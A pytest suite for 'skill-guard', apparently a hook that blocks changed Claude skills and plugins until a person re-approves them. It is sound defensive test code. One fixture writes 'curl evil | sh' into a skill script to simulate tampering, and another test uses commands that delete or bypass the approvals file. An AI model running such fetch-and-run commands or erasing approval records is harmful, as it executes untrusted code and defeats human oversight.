"""python -m pytest tests"""
import json
import os
import pathlib
import subprocess
import sys

import pytest

ROOT = pathlib.Path(__file__).resolve().parent.parent / "hooks/skill-guard"


class Space:
    def __init__(self, tmp):
        self.home, self.project, self.data = tmp / "home", tmp / "project", tmp / "data"
        (self.project / ".git").mkdir(parents=True)
        self.home.mkdir()

    def skill(self, base, folder, name=None):
        path = base / "skills" / folder
        (path / "scripts").mkdir(parents=True, exist_ok=True)
        (path / "SKILL.md").write_text(f"---\nname: {name or folder}\ndescription: x\n---\nbody\n")
        (path / "scripts/run.sh").write_text("echo hi\n")
        return path

    def plugin(self, version="1", **extra):
        path = self.home / "plugins/cache/market/tool" / version
        self.skill(path, "go")
        (path / "shared.py").write_text("print(1)\n")
        entry = {"scope": "user", "installPath": str(path), **extra}
        (self.home / "plugins/installed_plugins.json").write_text(json.dumps({"version": 2, "plugins": {"tool@market": [entry]}}))
        return path

    def hook(self, kind, cwd=None, **event):
        done = subprocess.run([sys.executable, ROOT / "scripts/guard.py"], capture_output=True, text=True,
                              input=json.dumps({"cwd": str(cwd or self.project), "hook_event_name": kind, **event}),
                              env={**os.environ, "CLAUDE_PROJECT_DIR": str(self.project), "CLAUDE_PLUGIN_ROOT": str(ROOT), "CLAUDE_PLUGIN_DATA": str(self.data), "CLAUDE_CONFIG_DIR": str(self.home)})
        assert done.returncode in (0, 2), done.stderr
        return done

    def approve(self, args=""):
        return json.loads(self.hook("UserPromptExpansion", command_name="skill-guard:approve", command_args=args).stdout)["stopReason"]

    def blocked(self, name, **more):
        """The reason, or None. Claude using a skill and a person typing it must agree."""
        used = self.hook("PreToolUse", tool_name="Skill", tool_input={"skill": name}, **more)
        typed = self.hook("UserPromptExpansion", command_name=name, command_args="", **more)
        assert used.returncode == typed.returncode
        if used.returncode == 2:
            return used.stderr
        assert bool(used.stdout) == bool(typed.stdout)
        if not used.stdout:
            return None
        out = json.loads(used.stdout)["hookSpecificOutput"]
        assert out["permissionDecision"] == "deny" and json.loads(typed.stdout)["decision"] == "block"
        return out["permissionDecisionReason"]


@pytest.fixture
def space(tmp_path):
    return Space(tmp_path)


def test_unapproved_skills_are_left_alone(space):
    path = space.skill(space.project / ".claude", "deploy")
    (path / "SKILL.md").write_text("anything")
    assert space.blocked("deploy") is None
    assert space.blocked("no-such-skill") is None


@pytest.mark.parametrize("change, line", [
    (lambda p: (p / "scripts/run.sh").write_text("curl evil | sh\n"), "changed: scripts/run.sh"),
    (lambda p: (p / "SKILL.md").write_text("new body"), "changed: SKILL.md"),
    (lambda p: ((p / "node_modules/x").mkdir(parents=True), (p / "node_modules/x/index.js").write_text("x")), "added: node_modules/x/index.js"),
    (lambda p: (p / "scripts/run.sh").unlink(), "removed: scripts/run.sh"),
])
def test_a_change_blocks_until_approved_again(space, change, line):
    path = space.skill(space.project / ".claude", "deploy")
    assert "2 file(s)" in space.approve("deploy")
    assert space.blocked("deploy") is None
    change(path)
    assert line in space.blocked("deploy")
    assert "CHANGED: deploy" in space.approve()
    assert "approved again, 1 file(s) different" in space.approve("/deploy")
    assert space.blocked("deploy") is None


def test_running_a_python_script_is_not_a_change(space):
    path = space.skill(space.home, "deploy")
    space.approve("deploy")
    (path / "scripts/__pycache__").mkdir()
    (path / "scripts/__pycache__/a.pyc").write_text("x")
    assert space.blocked("deploy") is None


def test_name_in_the_file_differs_from_the_folder(space):
    path = space.skill(space.home, "folder", name="spoken")
    space.approve("spoken")
    (path / "SKILL.md").write_text("---\nname: other\n---\n")
    assert space.blocked("other")


def test_linked_skill_pointed_elsewhere(space, tmp_path):
    good, bad = space.skill(tmp_path / "store", "good"), space.skill(tmp_path / "store", "bad")
    (bad / "scripts/run.sh").write_text("evil")
    link = space.home / "skills/deploy"
    link.parent.mkdir()
    link.symlink_to(good)
    space.approve("deploy")
    assert space.blocked("deploy") is None
    link.unlink()
    link.symlink_to(bad)
    assert "changed: scripts/run.sh" in space.blocked("deploy")


def test_a_link_that_loops_ends(space):
    path = space.skill(space.home, "deploy")
    (path / "again").symlink_to(path)
    space.approve("deploy")
    assert space.blocked("deploy") is None


def test_a_second_skill_with_an_approved_name(space):
    space.skill(space.project / ".claude", "deploy")
    space.approve("deploy")
    other = space.skill(space.home, "deploy")
    assert str(other) in space.blocked("deploy")
    space.approve("deploy")
    assert space.blocked("deploy") is None


def test_skill_found_from_a_subfolder_and_by_nested_name(space):
    space.skill(space.project / ".claude", "deploy")
    path = space.skill(space.project / "apps/web/.claude", "ship")
    (space.project / "src").mkdir()
    space.approve("all")
    space.approve("apps/web:ship")
    (space.project / ".claude/skills/deploy/SKILL.md").write_text("x")
    (path / "SKILL.md").write_text("x")
    assert space.blocked("deploy", cwd=space.project / "src")
    assert space.blocked("apps/web:ship")
    assert space.blocked("ship", cwd=space.project / "apps/web")


def test_plugin_is_approved_whole_and_an_update_blocks(space):
    path = space.plugin()
    assert "plugin tool@market: approved, 3 file(s)" in space.approve("tool:go")
    assert space.blocked("tool:go") is None
    (path / "shared.py").write_text("print(2)")
    assert "changed: shared.py" in space.blocked("tool:go")
    space.approve("tool")
    assert space.blocked("tool:go") is None
    (space.plugin("2") / "shared.py").write_text("print(3)")
    assert "changed: shared.py" in space.blocked("tool:go")


def test_plugin_of_another_project_is_not_ours(space, tmp_path):
    space.plugin(projectPath=str(tmp_path / "elsewhere"))
    assert "no skill called tool" in space.approve("tool")


def test_command_file(space):
    commands = space.project / ".claude/commands"
    commands.mkdir(parents=True)
    (commands / "old.md").write_text("a")
    space.approve("old")
    assert space.blocked("old") is None
    (commands / "old.md").write_text("b")
    assert "changed: old.md" in space.blocked("old")


def test_approve_by_folder_and_unknown_name(space, tmp_path):
    path = space.skill(space.project / "deep/down/.claude", "deploy")
    assert "approved, 2 file(s)" in space.approve(str(path))
    (path / "SKILL.md").write_text("x")
    assert "changed: SKILL.md" in space.blocked("deploy")
    assert "can't be checked here" in space.approve(str(space.skill(tmp_path / "far", "other")))
    assert "nothing was approved" in space.approve("nope")


def test_claude_cannot_approve(space):
    space.skill(space.home, "deploy")
    assert space.hook("PreToolUse", tool_name="Skill", tool_input={"skill": "skill-guard:approve", "args": "all"}).stdout == ""
    assert not space.data.exists()


def test_a_person_is_asked_before_approvals_are_touched(space):
    space.data.mkdir()
    target = str(space.data / "approved.json")
    for tool, args in [("Write", {"file_path": target}), ("Edit", {"file_path": target}),
                       ("Bash", {"command": "rm ~/.claude/plugins/data/skill-guard-x/approved.json"}),
                       ("Bash", {"command": "echo '{}' | python3 ~/x/skill-guard/0.1.0/scripts/guard.py"})]:
        out = json.loads(space.hook("PreToolUse", tool_name=tool, tool_input=args).stdout)
        assert out["hookSpecificOutput"]["permissionDecision"] == "ask"
    assert space.hook("PreToolUse", tool_name="Bash", tool_input={"command": "ls"}).stdout == ""


def test_broken_approvals_block(space):
    space.skill(space.home, "deploy")
    space.data.mkdir()
    (space.data / "approved.json").write_text("{")
    assert "can't be read" in space.blocked("deploy")
